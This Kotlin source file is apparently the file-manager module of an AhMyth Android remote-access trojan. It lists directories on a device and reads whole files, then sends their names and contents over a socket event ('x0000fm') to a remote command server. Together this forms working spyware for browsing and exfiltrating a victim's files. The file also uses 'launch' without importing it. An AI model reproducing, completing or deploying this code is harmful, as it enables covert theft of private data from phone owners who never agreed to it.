package ahmyth.mine.king.ahmyth

import android.util.Log
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import org.json.JSONArray
import org.json.JSONObject
import java.io.BufferedInputStream
import java.io.File
import java.io.FileInputStream

object FileManager {

    fun downloadFile(path: String) {
        if (path.isNullOrEmpty()) return

        CoroutineScope(Dispatchers.IO).launch {
            try {
                LogUtils.d("FileManager", "downloadFile", "Downloading file: $path")
                val file = File(path)
                if (!file.exists()) return@launch

                val size = file.length().toInt()
                val data = ByteArray(size)

                BufferedInputStream(FileInputStream(file)).use { buf ->
                    buf.read(data, 0, size)
                }

                val json = JSONObject()
                json.put("file", true)
                json.put("name", file.name)
                json.put("buffer", data)

                val socket = ConnectionManager.getSocket()
                socket?.emit("x0000fm", arrayOf(json))
                LogUtils.i("FileManager", "downloadFile", "File sent: ${file.name}")
            } catch (e: Exception) {
                LogUtils.e("FileManager", "downloadFile", "Error downloading file", e)
            }
        }
    }

    fun walk(path: String): JSONArray {
        val values = JSONArray()

        try {
            val dir = File(path)
            if (!dir.canRead()) {
                LogUtils.w("FileManager", "walk", "Cannot read directory: $path")
                return values
            }

            val files = dir.listFiles()
            if (files == null) return values

            // Add parent directory entry
            val parentObj = JSONObject()
            parentObj.put("name", "../")
            parentObj.put("isDir", true)
            parentObj.put("path", dir.parent)
            values.put(parentObj)

            for (file in files) {
                if (file.name.startsWith(".")) continue

                val fileObj = JSONObject()
                fileObj.put("name", file.name)
                fileObj.put("isDir", file.isDirectory)
                fileObj.put("path", file.absolutePath)
                values.put(fileObj)
            }
            LogUtils.d("FileManager", "walk", "Directory listing completed: $path, ${values.length()} items")
        } catch (e: Exception) {
            LogUtils.e("FileManager", "walk", "Error walking directory", e)
        }

        return values
    }
}